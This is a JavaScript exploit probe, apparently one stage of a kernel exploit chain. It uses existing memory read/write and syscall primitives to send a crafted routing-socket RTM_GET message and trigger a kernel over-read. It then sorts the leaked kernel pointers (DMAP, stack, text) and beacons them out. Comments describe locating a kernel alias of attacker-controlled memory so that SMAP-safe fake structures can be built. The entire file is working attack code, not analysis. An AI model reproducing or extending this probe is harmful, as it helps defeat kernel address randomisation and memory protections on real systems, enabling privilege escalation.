// probe439 — capture the RTM_GET reply heap pointers, especially the candidate
// DMAP alias at reply+0x1a0.
//
// The leak audit found: reply+0x150 = a freed 0x400 M_TEMP copy of our request
// (heap VA, user data), reply+0x160/168 = a live rtentry, and reply+0x1a0 whose
// low 32 bits match the user VA at +0x188. If +0x1a0 is a live DMAP alias of our
// user page, it is a kernel VA of memory we control (SMAP-safe fake structures).
//
// This probe does the same RTM over-read, fills the request with 0xaa marker,
// and beacons every candidate with a class tag (DMAP / stack / text / user), plus
// the stage request VA so the alias low bits can be compared.
//
// Rounds: 0 socket | 1 RTM leak + classify
const SYS = { socket: 97, write: 4, recvfrom: 29, nanosleep: 240, close: 6 };
let ch = 0, opt = 0, rtmts = 0, rtmFd = -1, rtmRecv = -2;
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0xaa);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function poc_prepare() {
  ch = malloc(0x1400);
  rtmts = malloc(16);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  globalThis.POC_ROUNDS = 2;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  writeRtmMsg();
  return [
    { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' },
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' },
    { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' },
    { rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function cls(v) {
  if (v === 0n) return '0';
  if (v < 0x10000000000n) return 'user';
  if ((v & 0xffffffffffff0000n) >= 0xffffc00000000000n && v < 0xffffd00000000000n) return 'DMAP';
  if (v >= 0xffffff0000000000n && v < 0xffffff9000000000n) return 'stack';
  if (v >= 0xffffffff80000000n) return 'text/data';
  return 'other';
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { rtmFd = num(v[1]); return false; }
  rtmRecv = num(v[4]);
  const reply = ch + 0x400;
  const rd = (off) => { try { return BigInt.asUintN(64, read64(reply + off)); } catch (x) { return 0n; } };
  const u188 = rd(0x188), a1a0 = rd(0x1a0);
  const lowMatch = (u188 & 0xffffffffn) === (a1a0 & 0xffffffffn) && u188 !== 0n;
  const parts = [0x150, 0x160, 0x168, 0x188, 0x198, 0x1a0, 0x1a8].map((o) => {
    const val = rd(o);
    return `+${o.toString(16)}=0x${val.toString(16)}(${cls(val)})`;
  });
  beacon('P439L', `recv=${rtmRecv}|req=0x${ch.toString(16)}|` + parts.join('|') + `|lowMatch=${lowMatch ? 1 : 0}`);
  return false;
}
function poc_finish() {}
